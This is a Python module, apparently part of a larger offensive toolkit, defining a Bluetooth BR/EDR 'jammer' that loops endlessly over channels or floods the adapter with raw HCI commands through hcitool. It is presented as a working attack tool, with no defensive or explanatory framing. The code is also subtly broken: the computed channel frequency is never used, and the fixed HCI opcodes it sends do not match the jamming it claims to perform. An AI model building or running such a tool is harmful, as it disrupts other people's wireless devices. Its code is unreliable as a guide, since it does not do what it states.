from ..core.utils import run_cmd, log, load_config
import asyncio

async def bredr_jammer(mode="sequential"):
    config = load_config()
    interface = config['bluetooth']['bredr']['interface']
    channels = list(range(0, 79))
    duration_ms = config['bluetooth']['bredr']['test_duration_ms']

    await run_cmd(['hciconfig', interface, 'up'])
    await run_cmd(['hciconfig', interface, 'noleadv'])
    await run_cmd(['hciconfig', interface, 'noscan'])

    async def sequential():
        cycle = 0
        while True:
            for ch in channels:
                freq = 2402000 + ch * 1000
                await run_cmd(['hcitool', 'cmd', '0x08', '0x0009', '0x01', '0x04'])
                await asyncio.sleep(duration_ms / 1000.0)
            cycle += 1
            print(f"[JAM] Ciclo {cycle} completado", end='\r')

    if mode == "flood":
        while True:
            for _ in range(100):
                await run_cmd(['hcitool', 'cmd', '0x03', '0x0001'])
                await asyncio.sleep(0.01)

    task = asyncio.create_task(sequential())
    try:
        await task
    except KeyboardInterrupt:
        task.cancel()